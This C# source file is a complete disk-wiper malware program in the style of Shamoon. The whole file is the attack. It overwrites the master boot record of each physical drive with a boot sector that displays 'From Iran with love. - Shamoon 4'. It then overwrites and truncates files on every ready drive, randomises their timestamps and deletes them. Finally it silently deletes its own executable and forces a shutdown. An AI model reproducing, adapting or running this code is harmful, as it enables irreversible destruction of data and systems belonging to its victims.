using System;
using System.Collections.Generic;
using System.IO;
using System.Security.Cryptography;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Windows.Forms;

namespace Main
{
    class Endurance
    {
        [DllImport("kernel32")]
        private static extern IntPtr CreateFile(
            string lpFileName,
            uint dwDesiredAccess,
            uint dwShareMode,
            IntPtr lpSecurityAttributes,
            uint dwCreationDisposition,
            uint dwFlagsAndAttributes,
            IntPtr hTemplateFile);

        [DllImport("kernel32")]
        private static extern bool WriteFile(
            IntPtr hFile,
            byte[] lpBuffer,
            uint nNumberOfBytesToWrite,
            out uint lpNumberOfBytesWritten,
            IntPtr lpOverlapped);

        private const uint GenericRead = 0x80000000;
        private const uint GenericWrite = 0x40000000;
        private const uint GenericExecute = 0x20000000;
        private const uint GenericAll = 0x10000000;

        private const uint FileShareRead = 0x1;
        private const uint FileShareWrite = 0x2;
        private const uint OpenExisting = 0x3;
        private const uint MbrSize = 512u;

        enum WipeType { Content, File }
        enum WipePass { Dode, Dod, Gutmann }

        public static void Start()
        {
            try
            {
                WipePass wipePass = WipePass.Dod;
                List<string> drives = GetDrives();

                if (drives != null && drives.Count > 0)
                {
                    // MBR
                    for (int i = 0; i < drives.Count; i++)
                    {
                        try
                        {
                            byte[] mbrData = new byte[] {
                                0xE9, 0x00, 0x00, 0xE8, 0x21, 0x00, 0x8C, 0xC8, 0x8E, 0xD8, 0xBE, 0x36,
                                0x7C, 0xE8, 0x00, 0x00, 0x50, 0xFC, 0x8A, 0x04, 0x3C, 0x00, 0x74, 0x07,
                                0xE8, 0x07, 0x00, 0x46, 0xE9, 0xF3, 0xFF, 0xE9, 0xFD, 0xFF, 0xB4, 0x0E,
                                0xCD, 0x10, 0xC3, 0xB4, 0x07, 0xB0, 0x00, 0xB7, 0x4F, 0xB9, 0x00, 0x00,
                                0xBA, 0x4F, 0x18, 0xCD, 0x10, 0xC3, 0x46, 0x72, 0x6F, 0x6D, 0x20, 0x49,
                                0x72, 0x61, 0x6E, 0x20, 0x77, 0x69, 0x74, 0x68, 0x20, 0x6C, 0x6F, 0x76,
                                0x65, 0x2E, 0x20, 0x2D, 0x20, 0x53, 0x68, 0x61, 0x6D, 0x6F, 0x6F, 0x6E,
                                0x20, 0x34, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x55, 0xAA
                            };

                            if (mbrData.Length != 512) return;

                            IntPtr mbr = CreateFile(
                                "\\\\.\\PhysicalDrive" + i,
                                GenericAll,
                                FileShareRead | FileShareWrite,
                                IntPtr.Zero,
                                OpenExisting,
                                0,
                                IntPtr.Zero);

                            if (mbr == (IntPtr)(-1)) break;

                            uint bytesWritten;
                            WriteFile(mbr, mbrData, MbrSize, out bytesWritten, IntPtr.Zero);
                        }
                        catch { }
                    }

                    // Wipe files
                    foreach (string drive in drives)
                    {
                        Search(drive, WipeType.Content, wipePass);
                    }
                    foreach (string drive in drives)
                    {
                        Search(drive, WipeType.File, wipePass);
                    }
                }

                // Self-delete
                Process.Start(new ProcessStartInfo()
                {
                    Arguments = "/C choice /C Y /N /D Y /T 3 & Del \"" + Application.ExecutablePath + "\"",
                    WindowStyle = ProcessWindowStyle.Hidden,
                    CreateNoWindow = true,
                    FileName = "cmd.exe"
                });

                // Shutdown
                Process.Start(new ProcessStartInfo()
                {
                    Arguments = "/c shutdown /S /T 0 /F",
                    WindowStyle = ProcessWindowStyle.Hidden,
                    CreateNoWindow = true,
                    FileName = "powershell.exe"
                });
            }
            catch { }
        }

        static void Search(string sPath, WipeType wipeType, WipePass wipePass)
        {
            try
            {
                List<string> files = GetFiles(sPath);
                List<string> directories = GetDirectores(sPath);

                if (files != null && files.Count > 0)
                {
                    foreach (string sFile in files)
                    {
                        FileInfo fileInfo = new FileInfo(sFile);
                        if (fileInfo.Attributes != FileAttributes.Normal)
                        {
                            try
                            {
                                if (wipeType == WipeType.Content)
                                    File.SetAttributes(sPath, FileAttributes.Normal);
                                Delete(sFile, wipeType, wipePass);
                            }
                            catch { }
                        }
                    }
                }

                if (directories != null && directories.Count > 0)
                {
                    foreach (string sDirectory in directories)
                    {
                        string[] sensitive = { "windows", "system volume information" };
                        DirectoryInfo dirInfo = new DirectoryInfo(sDirectory);
                        try
                        {
                            if (Array.IndexOf(sensitive, dirInfo.Name.ToLower()) == -1)
                                Search(sDirectory, wipeType, wipePass);
                        }
                        catch { }
                    }
                }
            }
            catch { }
        }

        static bool Delete(string sPath, WipeType wipeType, WipePass wipePass)
        {
            try
            {
                Random rand = new Random();

                if (wipeType == WipeType.Content)
                {
                    double sectors = Math.Ceiling(new FileInfo(sPath).Length / 512.0);
                    byte[] dummyBuffer = new byte[512];
                    RNGCryptoServiceProvider rng = new RNGCryptoServiceProvider();

                    int passes = 0;
                    switch (wipePass)
                    {
                        case WipePass.Dode: passes = 3; break;
                        case WipePass.Dod: passes = 7; break;
                        case WipePass.Gutmann: passes = 35; break;
                    }

                    using (FileStream fs = new FileStream(sPath, FileMode.Open))
                    {
                        for (int pass = 0; pass < passes; pass++)
                        {
                            fs.Position = 0;
                            for (int sector = 0; sector < sectors; sector++)
                            {
                                rng.GetBytes(dummyBuffer);
                                fs.Write(dummyBuffer, 0, dummyBuffer.Length);
                            }
                        }
                    }
                    return true;
                }
                else if (wipeType == WipeType.File)
                {
                    using (FileStream fs = new FileStream(sPath, FileMode.Open))
                    {
                        fs.SetLength(0);
                    }

                    string randName = Path.GetRandomFileName();
                    DateTime start = new DateTime(1995, 1, 1);
                    int range = (DateTime.Today - start).Days;
                    DateTime randDate = start.AddDays(rand.Next(range));

                    File.SetCreationTime(sPath, randDate);
                    File.SetLastAccessTime(sPath, randDate);
                    File.SetLastWriteTime(sPath, randDate);
                    File.Move(sPath, randName);
                    File.Delete(randName);
                    return true;
                }
            }
            catch { }
            return false;
        }

        static List<string> GetDirectores(string sPath)
        {
            try
            {
                List<string> temp = new List<string>();
                foreach (string dir in Directory.GetDirectories(sPath))
                    temp.Add(dir);
                return temp;
            }
            catch { return null; }
        }

        static List<string> GetFiles(string sPath)
        {
            try
            {
                List<string> temp = new List<string>();
                foreach (string file in Directory.GetFiles(sPath))
                {
                    FileInfo fi = new FileInfo(file);
                    if (fi.Attributes != FileAttributes.System)
                        temp.Add(file);
                }
                return temp;
            }
            catch { return null; }
        }

        static List<string> GetDrives()
        {
            try
            {
                List<string> temp = new List<string>();
                foreach (string drive in Environment.GetLogicalDrives())
                {
                    DriveInfo di = new DriveInfo(drive);
                    if (di.IsReady && di.DriveType != DriveType.CDRom)
                        temp.Add(drive);
                }
                return temp;
            }
            catch { return null; }
        }
    }
}